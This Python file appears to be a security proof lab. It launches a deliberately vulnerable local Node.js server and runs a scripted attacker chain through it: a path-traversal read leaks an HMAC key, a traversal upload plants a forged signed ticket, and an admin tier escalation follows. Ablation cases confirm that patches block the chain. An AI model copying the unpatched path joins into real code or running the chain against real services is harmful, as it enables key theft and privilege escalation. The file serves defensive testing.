"""proof_lab_node_chain.py -- Real 3-step zero-knowledge local Node.js HTTP exploit-chain proof lab.

Self-built local Node.js lab (zero external npm packages; pure `node:http`, `node:fs`, `node:path`,
`node:crypto`) demonstrating a true 3-step causal data-flow chain (`S1 -> S2 -> S3`) under a
zero-knowledge attacker boundary:
  - Server-internal CSPRNG key: the Node server generates its own 32-byte `hmac_key` internally
    (`crypto.randomBytes(32)`) and writes `config/signing.json`. The harness NEVER passes the key
    via environment variables, CLI args, or filesystem to the attacker.
  - Zero-knowledge attacker (`_zero_knowledge_attacker`): receives ONLY `http://127.0.0.1:<port>`
    (no disk paths, no env keys).
  - Step 1 (`GET /api/v1/docs?file=<name>`): unprivileged document reader with a path-traversal
    bug (unless `--patch-s1`) that leaks `config/signing.json` (`hmac_key`) over HTTP.
  - Step 2 (`PUT /api/v1/uploads?name=<name>`): unprivileged upload endpoint with a path-traversal
    bug (unless `--patch-s2`). Attacker computes `HMAC-SHA256(leaked_hmac_key, ticket_id:action:tier)`
    and plants a signed approval ticket in `approvals/`. Step 2 alone does NOT modify `admin_policy.json`.
  - Step 3 (`POST /api/v1/admin/promote`): privileged admin endpoint (no path traversal of its own)
    that verifies the HMAC signature with `crypto.timingSafeEqual`, consumes the single-use ticket,
    and mutates live administrative policy (`role_tier`, `feature_unlocked`, `audit_seq`).
  - Independent Oracle: verifies HTTP `GET /api/v1/admin/state` AND on-disk `state/admin_policy.json`
    SHA-256/JSON before and after every step.

7-Case Causal Ablation Matrix from clean State 0:
  1. `vuln_full_chain`:      S1 -> S2 -> S3 succeeds (`restricted` -> `admin_override`, `audit_seq: 0 -> 1`).
  2. `ablate_s1_patched`:    only S1 patched (`--patch-s1`) -> S1 `403`, attacker has no key -> state unchanged.
  3. `ablate_s2_patched`:    only S2 patched (`--patch-s2`) -> S1 leaks key, S2 `403` -> S3 `403`, state unchanged.
  4. `ablate_s3_direct`:     call S3 directly from State 0 without S1/S2 -> S3 `403`, state unchanged.
  5. `ablate_forged_key`:    skip S1, plant ticket with wrong/forged key via S2 -> S3 `403 invalid_hmac_signature`.
  6. `vuln_variant_dynamic`: alternate S1/S2 traversal paths + `elevated_ops` + fresh CSPRNG key -> succeeds.
  7. `clean_room_replay`:    brand-new temp dir + server + port + internal CSPRNG key replays `S1 -> S2 -> S3`.

Scope limits: self-built local Node.js lab (NOT a CVE, NOT OS privilege escalation, NOT RCE).

    python proof_lab_node_chain.py --self-check
    python proof_lab_node_chain.py --self-check --require-live-backend
"""

from __future__ import annotations

import argparse
import hashlib
import hmac
import json
import secrets
import shutil
import subprocess
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any

from models import strip_host_path
from proof_lab_core import (
    INTEGRITY_NOTE,
    SCHEMA_VERSION,
    BudgetTracker,
    LabBudget,
    build_lab_report,
    redact_value,
)

__all__ = [
    "NODE_SERVER_JS",
    "detect_node_backend",
    "evaluate_chain_oracle",
    "main",
    "run_node_chain_verification",
    "self_check",
]

NODE_SERVER_JS = r"""
'use strict';
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');

const args = process.argv.slice(2);
function getArg(flag, fallback) {
  const idx = args.indexOf(flag);
  return idx >= 0 && idx + 1 < args.length ? args[idx + 1] : fallback;
}
const PATCH_S1 = args.includes('--patch-s1');
const PATCH_S2 = args.includes('--patch-s2');
const WORK_DIR = path.resolve(getArg('--workdir', '.'));

const PUBLIC_DIR = path.join(WORK_DIR, 'public');
const CONFIG_DIR = path.join(WORK_DIR, 'config');
const UPLOADS_DIR = path.join(WORK_DIR, 'uploads');
const APPROVALS_DIR = path.join(WORK_DIR, 'approvals');
const STATE_DIR = path.join(WORK_DIR, 'state');

for (const d of [PUBLIC_DIR, CONFIG_DIR, UPLOADS_DIR, APPROVALS_DIR, STATE_DIR]) {
  fs.mkdirSync(d, { recursive: true });
}

// Server generates its own internal CSPRNG HMAC signing key (never passed via env/args)
const HMAC_KEY = crypto.randomBytes(32).toString('hex');
const HMAC_KEY_SHA256 = crypto.createHash('sha256').update(HMAC_KEY).digest('hex');

fs.writeFileSync(path.join(PUBLIC_DIR, 'readme.txt'), 'public lab documentation\n', 'utf8');
fs.writeFileSync(
  path.join(CONFIG_DIR, 'signing.json'),
  JSON.stringify({ hmac_key: HMAC_KEY, key_version: 1 }, null, 2),
  'utf8',
);

const POLICY_PATH = path.join(STATE_DIR, 'admin_policy.json');
let adminPolicy = {
  role_tier: 'restricted',
  feature_unlocked: false,
  approved_by_ticket_sha256: null,
  audit_seq: 0,
};
fs.writeFileSync(POLICY_PATH, JSON.stringify(adminPolicy, null, 2), 'utf8');

function readBody(req, limitBytes) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let total = 0;
    req.on('data', (c) => {
      total += c.length;
      if (total > limitBytes) {
        reject(new Error('body_too_large'));
        req.destroy();
        return;
      }
      chunks.push(c);
    });
    req.on('end', () => resolve(Buffer.concat(chunks).toString('utf8')));
    req.on('error', reject);
  });
}

function sendJson(res, status, obj) {
  const payload = JSON.stringify(obj);
  res.writeHead(status, { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) });
  res.end(payload);
}

function verifyTicketHmac(ticketId, action, targetTier, providedSigHex) {
  if (typeof providedSigHex !== 'string' || !/^[0-9a-f]{64}$/i.test(providedSigHex)) {
    return false;
  }
  const expectedHex = crypto
    .createHmac('sha256', HMAC_KEY)
    .update(`${ticketId}:${action}:${targetTier}`)
    .digest('hex');
  const a = Buffer.from(expectedHex, 'hex');
  const b = Buffer.from(providedSigHex, 'hex');
  return a.length === b.length && crypto.timingSafeEqual(a, b);
}

const server = http.createServer(async (req, res) => {
  try {
    const u = new URL(req.url, 'http://127.0.0.1');

    if (req.method === 'GET' && u.pathname === '/api/v1/admin/state') {
      return sendJson(res, 200, { patch_s1: PATCH_S1, patch_s2: PATCH_S2, policy: adminPolicy });
    }

    // Step 1 endpoint: unprivileged static doc reader
    if (req.method === 'GET' && u.pathname === '/api/v1/docs') {
      const fileParam = u.searchParams.get('file') || '';
      if (!fileParam || fileParam.length > 256) {
        return sendJson(res, 400, { ok: false, reason: 'invalid_file' });
      }
      let targetPath;
      if (PATCH_S1) {
        const resolved = path.resolve(PUBLIC_DIR, fileParam);
        const rel = path.relative(PUBLIC_DIR, resolved);
        if (!rel || rel.startsWith('..') || path.isAbsolute(rel) || fileParam.includes('..') || fileParam.includes('/') || fileParam.includes('\\')) {
          return sendJson(res, 403, { ok: false, reason: 'path_traversal_blocked' });
        }
        targetPath = resolved;
      } else {
        // Intentional vulnerable read join (confined inside lab WORK_DIR for host safety)
        const joined = path.resolve(path.join(PUBLIC_DIR, fileParam));
        const relWork = path.relative(WORK_DIR, joined);
        if (!relWork || relWork.startsWith('..') || path.isAbsolute(relWork)) {
          return sendJson(res, 403, { ok: false, reason: 'outside_lab_workdir' });
        }
        targetPath = joined;
      }
      if (!fs.existsSync(targetPath) || !fs.statSync(targetPath).isFile()) {
        return sendJson(res, 404, { ok: false, reason: 'doc_not_found' });
      }
      const content = fs.readFileSync(targetPath, 'utf8');
      return sendJson(res, 200, { ok: true, content });
    }

    // Step 2 endpoint: unprivileged draft upload
    if (req.method === 'PUT' && u.pathname === '/api/v1/uploads') {
      const name = u.searchParams.get('name') || '';
      if (!name || name.length > 256) {
        return sendJson(res, 400, { ok: false, reason: 'invalid_name' });
      }
      const body = await readBody(req, 16384);
      let targetPath;
      if (PATCH_S2) {
        const resolved = path.resolve(UPLOADS_DIR, name);
        const rel = path.relative(UPLOADS_DIR, resolved);
        if (!rel || rel.startsWith('..') || path.isAbsolute(rel) || name.includes('..') || name.includes('/') || name.includes('\\')) {
          return sendJson(res, 403, { ok: false, reason: 'path_traversal_blocked' });
        }
        targetPath = resolved;
      } else {
        // Intentional vulnerable write join (confined inside lab WORK_DIR for host safety)
        const joined = path.resolve(path.join(UPLOADS_DIR, name));
        const relWork = path.relative(WORK_DIR, joined);
        if (!relWork || relWork.startsWith('..') || path.isAbsolute(relWork)) {
          return sendJson(res, 403, { ok: false, reason: 'outside_lab_workdir' });
        }
        targetPath = joined;
      }
      fs.mkdirSync(path.dirname(targetPath), { recursive: true });
      fs.writeFileSync(targetPath, body, 'utf8');
      return sendJson(res, 201, { ok: true, stored_bytes: Buffer.byteLength(body) });
    }

    // Step 3 endpoint: privileged admin promotion requiring valid HMAC-signed approval ticket
    if (req.method === 'POST' && u.pathname === '/api/v1/admin/promote') {
      const body = await readBody(req, 8192);
      let reqData;
      try {
        reqData = JSON.parse(body);
      } catch {
        return sendJson(res, 400, { promoted: false, reason: 'invalid_json' });
      }
      const ticketId = String(reqData.ticket_id || '');
      const requestedTier = String(reqData.target_tier || 'admin_override');
      if (!/^[A-Za-z0-9_-]{8,64}$/.test(ticketId)) {
        return sendJson(res, 400, { promoted: false, reason: 'invalid_ticket_id' });
      }
      if (!/^[a-z0-9_]{3,32}$/.test(requestedTier) || requestedTier === 'restricted') {
        return sendJson(res, 400, { promoted: false, reason: 'invalid_target_tier' });
      }
      const ticketPath = path.join(APPROVALS_DIR, `ticket_${ticketId}.json`);
      if (!fs.existsSync(ticketPath)) {
        return sendJson(res, 403, { promoted: false, reason: 'missing_approval_ticket' });
      }
      let ticket;
      try {
        ticket = JSON.parse(fs.readFileSync(ticketPath, 'utf8'));
      } catch {
        return sendJson(res, 403, { promoted: false, reason: 'malformed_approval_ticket' });
      }
      if (ticket.approved !== true || ticket.action !== 'promote_tier' || ticket.target_tier !== requestedTier || ticket.consumed === true) {
        return sendJson(res, 403, { promoted: false, reason: 'approval_ticket_rejected' });
      }
      if (!verifyTicketHmac(ticketId, ticket.action, requestedTier, ticket.hmac_sig)) {
        return sendJson(res, 403, { promoted: false, reason: 'invalid_hmac_signature' });
      }

      // Consume ticket (single-use) and mutate administrative policy
      ticket.consumed = true;
      fs.writeFileSync(ticketPath, JSON.stringify(ticket, null, 2), 'utf8');

      const ticketHash = crypto.createHash('sha256').update(ticketId).digest('hex');
      adminPolicy = {
        role_tier: requestedTier,
        feature_unlocked: true,
        approved_by_ticket_sha256: ticketHash,
        audit_seq: adminPolicy.audit_seq + 1,
      };
      fs.writeFileSync(POLICY_PATH, JSON.stringify(adminPolicy, null, 2), 'utf8');
      return sendJson(res, 200, { promoted: true, policy: adminPolicy });
    }

    return sendJson(res, 404, { error: 'not_found' });
  } catch (err) {
    return sendJson(res, 500, { error: String(err && err.message ? err.message : err) });
  }
});

server.listen(0, '127.0.0.1', () => {
  const addr = server.address();
  // Emit ONLY port and SHA-256 digest of HMAC_KEY (never the raw key)
  process.stdout.write(JSON.stringify({ ready: true, port: addr.port, hmac_key_sha256: HMAC_KEY_SHA256 }) + '\n');
});
"""


def detect_node_backend(*, force_backend: str | None = None) -> dict[str, Any]:
    """Detect local Node.js runtime."""
    if force_backend == "none":
        return {"available": False, "node_path": None, "node_version": None}
    node_bin = shutil.which("node")
    if not node_bin:
        return {"available": False, "node_path": None, "node_version": None}
    try:
        p = subprocess.run([node_bin, "--version"], capture_output=True, text=True, timeout=5.0)
        if p.returncode == 0 and p.stdout.strip():
            return {"available": True, "node_path": node_bin, "node_version": p.stdout.strip()}
    except Exception:
        pass
    return {"available": False, "node_path": None, "node_version": None}


def _sha256_file(path: Path) -> str | None:
    if not path.is_file():
        return None
    return hashlib.sha256(path.read_bytes()).hexdigest()


def _http_json(
    url: str,
    *,
    method: str = "GET",
    body: bytes | None = None,
    timeout_s: float = 5.0,
) -> tuple[int, dict[str, Any]]:
    headers = {"Content-Type": "application/json"} if body is not None else {}
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout_s) as resp:
            raw = resp.read().decode("utf-8", errors="replace")
            return int(resp.status), json.loads(raw)
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", errors="replace")
        try:
            parsed = json.loads(raw)
        except Exception:
            parsed = {"raw_error": raw[:200]}
        return int(exc.code), parsed


def _zero_knowledge_attacker(
    base_url: str,
    *,
    run_s1: bool,
    run_s2: bool,
    doc_traversal_path: str,
    upload_traversal_prefix: str,
    ticket_id: str,
    target_tier: str,
    forged_key_override: str | None = None,
    post_step_hook: Any | None = None,
) -> dict[str, Any]:
    """Zero-knowledge HTTP-only attacker: receives ONLY `base_url` (zero env keys, zero disk paths)."""
    s1_status: int | None = None
    s1_reason: str | None = None
    acquired_key: str | None = None
    acquired_key_sha256: str | None = None

    # Step 1: exploit doc reader to leak internal signing key over HTTP
    if run_s1:
        qfile = urllib.parse.quote(doc_traversal_path, safe="")
        s1_code, s1_body = _http_json(f"{base_url}/api/v1/docs?file={qfile}", method="GET")
        s1_status = s1_code
        if s1_code == 200 and isinstance(s1_body.get("content"), str):
            try:
                leaked = json.loads(s1_body["content"])
                if isinstance(leaked.get("hmac_key"), str) and len(leaked["hmac_key"]) >= 32:
                    acquired_key = leaked["hmac_key"]
                    acquired_key_sha256 = hashlib.sha256(acquired_key.encode("utf-8")).hexdigest()
                    s1_reason = "key_acquired_via_http"
                else:
                    s1_reason = "no_key_in_doc"
            except Exception:
                s1_reason = "non_json_doc"
        else:
            s1_reason = str(s1_body.get("reason") or "rejected")
    if post_step_hook:
        post_step_hook("after_s1")

    # Step 2: compute HMAC-SHA256 using key from S1 (or forged override in ablation test) and plant ticket
    signing_key = forged_key_override if forged_key_override is not None else acquired_key
    s2_status: int | None = None
    s2_reason: str | None = None
    s2_input_sha: str | None = None
    if run_s2 and signing_key is not None:
        sig_hex = hmac.new(
            signing_key.encode("utf-8"),
            f"{ticket_id}:promote_tier:{target_tier}".encode(),
            hashlib.sha256,
        ).hexdigest()
        ticket_payload = json.dumps(
            {
                "ticket_id": ticket_id,
                "action": "promote_tier",
                "target_tier": target_tier,
                "approved": True,
                "hmac_sig": sig_hex,
            }
        ).encode("utf-8")
        s2_input_sha = hashlib.sha256(ticket_payload).hexdigest()
        upload_name = f"{upload_traversal_prefix}approvals/ticket_{ticket_id}.json"
        qname = urllib.parse.quote(upload_name, safe="")
        s2_code, s2_body = _http_json(
            f"{base_url}/api/v1/uploads?name={qname}",
            method="PUT",
            body=ticket_payload,
        )
        s2_status = s2_code
        s2_reason = str(s2_body.get("reason") or ("ok" if s2_body.get("ok") else "rejected"))
    elif run_s2 and signing_key is None:
        s2_reason = "skipped_missing_s1_key"
    if post_step_hook:
        post_step_hook("after_s2")

    # Step 3: invoke privileged admin promote endpoint
    s3_payload = json.dumps({"ticket_id": ticket_id, "target_tier": target_tier}).encode("utf-8")
    s3_input_sha = hashlib.sha256(s3_payload).hexdigest()
    s3_code, s3_body = _http_json(
        f"{base_url}/api/v1/admin/promote",
        method="POST",
        body=s3_payload,
    )
    if post_step_hook:
        post_step_hook("after_s3")

    return {
        "step1_http_status": s1_status,
        "step1_reason": s1_reason,
        "step1_leaked_key_sha256": acquired_key_sha256,
        "step2_http_status": s2_status,
        "step2_reason": s2_reason,
        "step2_input_sha256": s2_input_sha,
        "step3_http_status": s3_code,
        "step3_reason": str(s3_body.get("reason") or ("promoted" if s3_body.get("promoted") else "rejected")),
        "step3_input_sha256": s3_input_sha,
    }


def evaluate_chain_oracle(
    *,
    pre_http_state: dict[str, Any],
    post_s1_http_state: dict[str, Any],
    post_s2_http_state: dict[str, Any],
    post_s3_http_state: dict[str, Any],
    pre_disk_sha256: str | None,
    post_s1_disk_sha256: str | None,
    post_s2_disk_sha256: str | None,
    post_s3_disk_sha256: str | None,
    post_s3_disk_policy: dict[str, Any] | None,
    s1_key_matched_server: bool,
    s2_ticket_exists_after_s2: bool,
    expected_target_tier: str,
    expected_ticket_sha256: str,
) -> dict[str, Any]:
    """Independent 3-step chain oracle verifying HTTP + disk state transitions at S0, S1, S2, and S3."""
    pre_clean = (
        pre_http_state.get("role_tier") == "restricted"
        and pre_http_state.get("feature_unlocked") is False
        and pre_http_state.get("audit_seq") == 0
    )
    # Neither S1 nor S2 may directly mutate admin_policy.json
    s1_isolated = (
        post_s1_http_state.get("role_tier") == "restricted"
        and post_s1_http_state.get("audit_seq") == 0
        and pre_disk_sha256 == post_s1_disk_sha256
    )
    s2_isolated = (
        post_s2_http_state.get("role_tier") == "restricted"
        and post_s2_http_state.get("audit_seq") == 0
        and pre_disk_sha256 == post_s2_disk_sha256
    )

    s3_http_mutated = (
        post_s3_http_state.get("role_tier") == expected_target_tier
        and post_s3_http_state.get("feature_unlocked") is True
        and post_s3_http_state.get("audit_seq") == 1
        and post_s3_http_state.get("approved_by_ticket_sha256") == expected_ticket_sha256
    )
    s3_disk_mutated = (
        post_s3_disk_policy is not None
        and post_s3_disk_sha256 is not None
        and post_s3_disk_sha256 != pre_disk_sha256
        and post_s3_disk_policy.get("role_tier") == expected_target_tier
        and post_s3_disk_policy.get("feature_unlocked") is True
        and post_s3_disk_policy.get("audit_seq") == 1
        and post_s3_disk_policy.get("approved_by_ticket_sha256") == expected_ticket_sha256
    )
    chain_verified = (
        pre_clean
        and s1_key_matched_server
        and s1_isolated
        and s2_ticket_exists_after_s2
        and s2_isolated
        and s3_http_mutated
        and s3_disk_mutated
    )
    unchanged = (
        pre_clean
        and post_s3_http_state.get("role_tier") == "restricted"
        and post_s3_http_state.get("feature_unlocked") is False
        and post_s3_http_state.get("audit_seq") == 0
        and post_s3_disk_sha256 == pre_disk_sha256
    )
    return {
        "pre_state_clean": pre_clean,
        "step1_server_key_acquired": s1_key_matched_server,
        "step1_did_not_mutate_admin_policy": s1_isolated,
        "step2_approval_ticket_created": s2_ticket_exists_after_s2,
        "step2_did_not_mutate_admin_policy": s2_isolated,
        "step3_http_admin_mutated": s3_http_mutated,
        "step3_disk_admin_mutated": s3_disk_mutated,
        "chain_verified": chain_verified,
        "admin_state_unchanged": unchanged,
    }


def _run_single_node_case(
    *,
    node_bin: str,
    patch_s1: bool,
    patch_s2: bool,
    run_s1: bool,
    run_s2: bool,
    doc_traversal_path: str,
    upload_traversal_prefix: str,
    target_tier: str,
    use_forged_key: bool = False,
    timeout_s: float = 10.0,
) -> dict[str, Any]:
    """Launch fresh isolated Node server in clean temp workspace, run zero-knowledge attacker, verify oracle."""
    ticket_id = f"tk_{secrets.token_hex(8)}"
    ticket_id_sha256 = hashlib.sha256(ticket_id.encode("utf-8")).hexdigest()
    forged_key = secrets.token_hex(32) if use_forged_key else None

    with tempfile.TemporaryDirectory(prefix="tg_node_3chain_") as td:
        work = Path(td)
        server_js = work / "server.js"
        server_js.write_text(NODE_SERVER_JS, encoding="utf-8")
        policy_path = work / "state" / "admin_policy.json"
        ticket_path = work / "approvals" / f"ticket_{ticket_id}.json"
        signing_path = work / "config" / "signing.json"

        cmd = [node_bin, str(server_js), "--workdir", str(work)]
        if patch_s1:
            cmd.append("--patch-s1")
        if patch_s2:
            cmd.append("--patch-s2")
        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            encoding="utf-8",
            errors="replace",
        )
        raw_server_key = ""
        try:
            assert proc.stdout is not None
            t_start = time.monotonic()
            ready_line = ""
            while time.monotonic() - t_start < timeout_s:
                line = proc.stdout.readline()
                if line:
                    ready_line = line.strip()
                    break
                if proc.poll() is not None:
                    break
                time.sleep(0.02)
            if not ready_line:
                raise RuntimeError("node_server_failed_to_start")
            ready_meta = json.loads(ready_line)
            port = int(ready_meta["port"])
            server_key_sha256 = str(ready_meta["hmac_key_sha256"])
            base_url = f"http://127.0.0.1:{port}"

            # Pre-state observation
            st_pre_code, st_pre_body = _http_json(f"{base_url}/api/v1/admin/state")
            pre_http_state = st_pre_body.get("policy") or {}
            pre_disk_sha = _sha256_file(policy_path)

            snapshots: dict[str, dict[str, Any]] = {}

            def _observe(stage: str) -> None:
                _, st_body = _http_json(f"{base_url}/api/v1/admin/state")
                snapshots[stage] = {
                    "http_state": st_body.get("policy") or {},
                    "disk_sha256": _sha256_file(policy_path),
                    "ticket_exists": ticket_path.is_file(),
                    "disk_policy": json.loads(policy_path.read_text(encoding="utf-8")) if policy_path.is_file() else None,
                }

            # Zero-knowledge attacker receives ONLY `base_url`
            atk = _zero_knowledge_attacker(
                base_url,
                run_s1=run_s1,
                run_s2=run_s2,
                doc_traversal_path=doc_traversal_path,
                upload_traversal_prefix=upload_traversal_prefix,
                ticket_id=ticket_id,
                target_tier=target_tier,
                forged_key_override=forged_key,
                post_step_hook=_observe,
            )

            s1_key_matched = bool(atk["step1_leaked_key_sha256"]) and atk["step1_leaked_key_sha256"] == server_key_sha256
            oracle = evaluate_chain_oracle(
                pre_http_state=pre_http_state,
                post_s1_http_state=snapshots["after_s1"]["http_state"],
                post_s2_http_state=snapshots["after_s2"]["http_state"],
                post_s3_http_state=snapshots["after_s3"]["http_state"],
                pre_disk_sha256=pre_disk_sha,
                post_s1_disk_sha256=snapshots["after_s1"]["disk_sha256"],
                post_s2_disk_sha256=snapshots["after_s2"]["disk_sha256"],
                post_s3_disk_sha256=snapshots["after_s3"]["disk_sha256"],
                post_s3_disk_policy=snapshots["after_s3"]["disk_policy"],
                s1_key_matched_server=s1_key_matched,
                s2_ticket_exists_after_s2=bool(snapshots["after_s2"]["ticket_exists"]),
                expected_target_tier=target_tier,
                expected_ticket_sha256=ticket_id_sha256,
            )
            # Read server key AFTER run solely to verify zero raw-key leakage in report JSON
            if signing_path.is_file():
                raw_server_key = str(json.loads(signing_path.read_text(encoding="utf-8")).get("hmac_key") or "")

            return {
                "patch_s1": patch_s1,
                "patch_s2": patch_s2,
                "run_s1": run_s1,
                "run_s2": run_s2,
                "use_forged_key": use_forged_key,
                "target_tier": target_tier,
                "server_key_sha256": server_key_sha256,
                "ticket_sha256": ticket_id_sha256,
                "pre_http_status": st_pre_code,
                **atk,
                "pre_disk_sha256": pre_disk_sha,
                "post_s1_disk_sha256": snapshots["after_s1"]["disk_sha256"],
                "post_s2_disk_sha256": snapshots["after_s2"]["disk_sha256"],
                "post_s3_disk_sha256": snapshots["after_s3"]["disk_sha256"],
                "pre_http_state": pre_http_state,
                "post_s3_http_state": snapshots["after_s3"]["http_state"],
                "oracle": oracle,
                "_raw_keys_for_leak_check": [k for k in (raw_server_key, forged_key) if k],
            }
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=3.0)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait(timeout=2.0)


def run_node_chain_verification(
    *,
    budget: LabBudget | None = None,
    force_backend: str | None = None,
) -> dict[str, Any]:
    """Run the 7-case zero-knowledge 3-step Node.js HTTP causal ablation matrix."""
    lab_budget = budget or LabBudget(max_attempts=7, max_wall_s=45.0, max_output_bytes=32768)
    tracker = BudgetTracker(lab_budget)
    server_sha = hashlib.sha256(NODE_SERVER_JS.encode("utf-8")).hexdigest()

    backend = detect_node_backend(force_backend=force_backend)
    if not backend["available"]:
        return build_lab_report(
            input_sha256=server_sha,
            build_variant="vulnerable",
            budget=lab_budget,
            budget_usage=tracker.to_usage_dict(),
            initial_state_sha256=server_sha,
            verdict="not_tried",
            commands=["detect_node_backend"],
            logs=["missing_node_runtime"],
            extra={"environment_status": "missing_node_runtime"},
        )

    node_bin = str(backend["node_path"])
    case_specs = (
        # name, patch_s1, patch_s2, run_s1, run_s2, doc_path, upload_prefix, tier, forged_key
        ("vuln_full_chain", False, False, True, True, "../config/signing.json", "sub/../../", "admin_override", False),
        ("ablate_s1_patched", True, False, True, True, "../config/signing.json", "sub/../../", "admin_override", False),
        ("ablate_s2_patched", False, True, True, True, "../config/signing.json", "sub/../../", "admin_override", False),
        ("ablate_s3_direct", False, False, False, False, "../config/signing.json", "sub/../../", "admin_override", False),
        ("ablate_forged_key", False, False, False, True, "../config/signing.json", "sub/../../", "admin_override", True),
        ("vuln_variant_dynamic", False, False, True, True, "sub/../../config/signing.json", "a/b/../../../", "elevated_ops", False),
        ("clean_room_replay", False, False, True, True, "../config/signing.json", "sub/../../", "admin_override", False),
    )

    t0 = time.perf_counter()
    cases: dict[str, dict[str, Any]] = {}
    raw_keys: list[str] = []
    try:
        for name, p_s1, p_s2, r_s1, r_s2, doc_p, up_p, tier, forged in case_specs:
            if not tracker.consume_attempt():
                return build_lab_report(
                    input_sha256=server_sha,
                    build_variant="vulnerable",
                    budget=lab_budget,
                    budget_usage=tracker.to_usage_dict(),
                    initial_state_sha256=server_sha,
                    verdict="inconclusive",
                    commands=["run_node_chain_cases"],
                    logs=["budget_exhausted"],
                    extra={"cases": cases},
                )
            res = _run_single_node_case(
                node_bin=node_bin,
                patch_s1=p_s1,
                patch_s2=p_s2,
                run_s1=r_s1,
                run_s2=r_s2,
                doc_traversal_path=doc_p,
                upload_traversal_prefix=up_p,
                target_tier=tier,
                use_forged_key=forged,
            )
            raw_keys.extend(res.pop("_raw_keys_for_leak_check"))
            cases[name] = res
    except Exception as exc:
        return build_lab_report(
            input_sha256=server_sha,
            build_variant="vulnerable",
            budget=lab_budget,
            budget_usage=tracker.to_usage_dict(),
            initial_state_sha256=server_sha,
            verdict="error",
            commands=["run_node_chain_cases"],
            logs=[strip_host_path(f"{type(exc).__name__}:{exc}")],
            extra={"environment_status": f"node_harness_error:{type(exc).__name__}", "cases": cases},
        )

    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 2)
    full_ok = cases["vuln_full_chain"]["oracle"]["chain_verified"] is True
    s1_ablated = (
        cases["ablate_s1_patched"]["oracle"]["admin_state_unchanged"] is True
        and cases["ablate_s1_patched"]["step1_http_status"] == 403
        and cases["ablate_s1_patched"]["step3_http_status"] == 403
    )
    s2_ablated = (
        cases["ablate_s2_patched"]["oracle"]["admin_state_unchanged"] is True
        and cases["ablate_s2_patched"]["step1_http_status"] == 200
        and cases["ablate_s2_patched"]["step2_http_status"] == 403
        and cases["ablate_s2_patched"]["step3_http_status"] == 403
    )
    s3_direct_blocked = (
        cases["ablate_s3_direct"]["oracle"]["admin_state_unchanged"] is True
        and cases["ablate_s3_direct"]["step3_http_status"] == 403
    )
    forged_key_blocked = (
        cases["ablate_forged_key"]["oracle"]["admin_state_unchanged"] is True
        and cases["ablate_forged_key"]["step2_http_status"] == 201
        and cases["ablate_forged_key"]["step3_http_status"] == 403
        and cases["ablate_forged_key"]["step3_reason"] == "invalid_hmac_signature"
    )
    variant_ok = (
        cases["vuln_variant_dynamic"]["oracle"]["chain_verified"] is True
        and cases["vuln_variant_dynamic"]["post_s3_http_state"]["role_tier"] == "elevated_ops"
        and cases["vuln_variant_dynamic"]["server_key_sha256"] != cases["vuln_full_chain"]["server_key_sha256"]
    )
    replay_ok = (
        cases["clean_room_replay"]["oracle"]["chain_verified"] is True
        and cases["clean_room_replay"]["server_key_sha256"] != cases["vuln_full_chain"]["server_key_sha256"]
        and cases["clean_room_replay"]["ticket_sha256"] != cases["vuln_full_chain"]["ticket_sha256"]
    )

    all_verified = all((full_ok, s1_ablated, s2_ablated, s3_direct_blocked, forged_key_blocked, variant_ok, replay_ok))
    verdict = "confirmed" if all_verified else "refuted"

    report = build_lab_report(
        input_sha256=server_sha,
        build_variant="vulnerable",
        budget=lab_budget,
        budget_usage=tracker.to_usage_dict(),
        initial_state_sha256=server_sha,
        verdict=verdict,
        commands=[
            "node server.js [--patch-s1] [--patch-s2]",
            "GET /api/v1/docs",
            "PUT /api/v1/uploads",
            "POST /api/v1/admin/promote",
            "GET /api/v1/admin/state",
        ],
        logs=[f"node={backend['node_version']} cases=7 elapsed_ms={elapsed_ms} all_verified={all_verified}"],
        extra={
            "node_version": backend["node_version"],
            "server_source_sha256": server_sha,
            "zero_knowledge_attacker_boundary": True,
            "chain_assertions": {
                "vuln_full_chain_verified": full_ok,
                "ablate_s1_patched_blocks_chain": s1_ablated,
                "ablate_s2_patched_blocks_chain": s2_ablated,
                "ablate_s3_direct_rejected": s3_direct_blocked,
                "ablate_forged_key_rejected_by_hmac": forged_key_blocked,
                "variant_dynamic_key_and_path_verified": variant_ok,
                "clean_room_replay_verified": replay_ok,
            },
            "cases": cases,
            "limits": {
                "scope": "self-built 3-step zero-knowledge local Node.js HTTP chain (doc read leak -> HMAC-signed ticket upload -> admin tier promotion); NOT a CVE, NOT OS privilege escalation, NOT RCE",
                "isolation": "ephemeral 127.0.0.1 port + per-case temp workspace + server-internal CSPRNG key + explicit subprocess termination",
                "integrity_note": INTEGRITY_NOTE,
            },
        },
    )
    dumped = json.dumps(report)
    report["no_raw_key_leaked"] = bool(raw_keys) and all(k not in dumped for k in raw_keys)
    return report


def self_check(*, require_live_backend: bool = False) -> dict[str, Any]:
    """Verify offline 3-step oracle contracts + live 7-case zero-knowledge Node.js HTTP chain."""
    c_pos = evaluate_chain_oracle(
        pre_http_state={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0},
        post_s1_http_state={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0},
        post_s2_http_state={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0},
        post_s3_http_state={"role_tier": "admin_override", "feature_unlocked": True, "audit_seq": 1, "approved_by_ticket_sha256": "abc"},
        pre_disk_sha256="sha_pre",
        post_s1_disk_sha256="sha_pre",
        post_s2_disk_sha256="sha_pre",
        post_s3_disk_sha256="sha_post",
        post_s3_disk_policy={"role_tier": "admin_override", "feature_unlocked": True, "audit_seq": 1, "approved_by_ticket_sha256": "abc"},
        s1_key_matched_server=True,
        s2_ticket_exists_after_s2=True,
        expected_target_tier="admin_override",
        expected_ticket_sha256="abc",
    )
    c_neg = evaluate_chain_oracle(
        pre_http_state={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0},
        post_s1_http_state={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0},
        post_s2_http_state={"role_tier": "restricted", "feature_unlocked": False, "audit_seq": 0},
